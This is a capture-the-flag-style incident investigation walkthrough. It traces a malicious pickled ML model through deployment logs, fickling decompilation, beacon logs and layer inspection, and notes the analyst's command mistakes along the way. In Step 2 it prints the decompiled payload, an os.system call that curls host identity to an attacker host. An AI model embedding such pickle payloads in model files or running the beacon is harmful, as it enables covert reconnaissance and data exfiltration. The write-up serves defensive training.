# Case Study: Full Incident Investigation Walkthrough

A synthesis-style investigation combining deployment log analysis, pickle decompilation, beacon log analysis, and model architecture inspection into a single incident. Kept as a full account — including the mistakes made and corrected along the way — because real investigations rarely go in a straight line.

## Methodology (reusable on future investigations)

This type of exercise doesn't teach a new technique in isolation — it tests whether the right tool gets reached for at the right moment, across techniques that are individually simple but easy to reach for out of habit rather than fit. The core skill is matching the **question's wording** to the correct tool, not defaulting to a favorite one.

| If the question says... | ...use this |
|---|---|
| "Read the [log name] at [path]" | `cat` or `grep` on that exact file — not a scanning tool |
| "Decompile the model" / "what function does the payload use" | A decompilation tool (plain, no flags) — gives readable source |
| "What severity / what unsafe operator" | A model scanner — gives a structured severity verdict |
| A specific inspection script is named explicitly | Use exactly that tool — don't substitute a different one out of habit |
| "Split across two artifacts" / "recover the complete flag" | Read **both** named files; the answer is a concatenation, not in either file alone |

### Common command mistakes worth knowing

- **`cd` on a file path** → "Not a directory" error. `cd` only works on folders; use `cat`/`less` to read a file's contents.
- **Missing a space** between a script path and its argument (`script.py/some/file`) → the shell reads it as one merged path and throws the same error, for a different underlying reason.
- **Guessing a file's path** instead of using `find` to get the real path — avoids wasted attempts on invented paths.
- **Reading a log's field label as if it were the value** (e.g. submitting "REQUEST POST" when only "POST" was being asked for). Field labels are never part of the answer.
- **Confusing a decompiled variable name with the actual function being called.** The real function name is the literal word in the import statement and right before the call — placeholder variable names are never the answer.

---

## Step-by-step account of this investigation

### Step 1: reading the deployment log

First attempt: `cd` directly on the log file path — failed with "Not a directory," since it's a file, not a folder. Repeated the mistake once before switching approach.

**Fix:** used `cat` on the file instead. This surfaced the key line identifying the source organization behind a suspicious model replacement.

### Step 2: decompiling the production model

**Question:** what Python function does the payload use to execute the shell command?

Initial uncertainty: recalled a filename from an earlier, separate exercise rather than checking what *this* investigation's own deployment log had actually named. Caught and corrected before submitting — the deployment log had already named the real file.

```
$ fickling production_model.pkl
```

```python
from os import system
_var0 = system('curl "http://attacker.com/beacon" -d "host=$(hostname)"')
result0 = _var0
```

**Answer:** `system` — read directly off the import line and call site, not guessed from a prior exercise's payload shape.

### Step 3: identifying the host-identity shell command

Same decompiled output answers this directly: the curl command's data argument is `host=$(hostname)` — the shell command capturing the host's identity is `hostname`.

### Step 4: the HTTP method question

Reading the beacon capture log surfaced: `REQUEST POST /beacon HTTP/1.1`

First submission attempt: `"request post"` — **incorrect**. The mistake was submitting the log's field label (`REQUEST`) together with the value (`POST`), rather than isolating just the value.

**Correct answer:** `POST` — the expected answer format was itself a clue that the label word couldn't be part of the intended answer.

### Step 5: the split-flag question

**Question:** the attacker split an identifier across two artifacts — recover the complete value from both.

**Piece 1** — from the beacon log's payload line, initially cut off in a narrow terminal view and needed re-reading at full width to confirm the complete string.

Command-syntax mistake along the way: ran a `find` command successfully to locate a target file, then ran the inspection script with **no space** between the script path and the file path — the shell merged them into one invalid path and threw the same "Not a directory" error as Step 1, but for a different underlying reason (merged paths vs. a file treated as a folder).

**Fix:** added the missing space, ran successfully.

**Piece 2** — from the inspection script's output, an explicitly labeled field containing the second half of the identifier.

**Assembly:** concatenating Piece 1 + Piece 2 in order produced the complete answer — a fitting result given the second half came from a model layer warning that had been sitting in plain view of the architecture inspection output the entire time.

---

## Key lessons from this investigation

- Always re-verify a file path/filename from the **current** investigation's own evidence rather than recalling one from a previous, separate exercise — even when the structure looks similar.
- A log line's field **label** is never part of the answer when a question asks for a specific **value** — read past the label to the actual data.
- Missing whitespace between command arguments is a distinct, common error from treating a file as a directory — both produce similar-looking errors, but for different underlying reasons worth being able to tell apart quickly.
- When a question explicitly says information is split across two artifacts, the answer is a literal concatenation — don't keep searching one file expecting to find the whole thing there.
